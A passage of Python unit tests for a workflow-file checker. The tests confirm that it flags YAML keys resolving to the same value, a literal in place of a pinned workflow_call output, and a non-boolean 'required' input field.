def test_the_shared_file_refuses_two_keys_that_are_the_same_value_once_yaml_has_resolved_them(what):
    found = l2_secret_findings(SHARED, load_text(SHARED_KEY_COLLISION_PLANTS[what]))
    assert any("two keys that construct to the same value" in f for f in found), found


def test_the_collision_is_found_on_the_composed_nodes_with_its_line():
    assert ("two keys that construct to the same value", 5) in yaml_features("a: 1\nb:\n  c: 1\n  true: 2\n  yes: 3\n")


# P2-3: the reviewer's surviving plants
def test_the_shared_file_refuses_a_literal_output_value_by_the_output_pin():
    wf = load_text(sh("value: ${{ jobs.leak-check.outputs.pr_text_sha256 }}", "value: literal"))
    found = l2_secret_findings(SHARED, wf)
    assert any("declares workflow_call output 'pr_text_sha256'" in f for f in found), found


def test_the_shared_file_refuses_required_zero_by_the_input_pins_type_check():
    wf = load_text(sh("required: false", "required: 0"))
    found = l2_secret_findings(SHARED, wf)
    assert any("declares workflow_call input 'allowed_terms'" in f for f in found), found
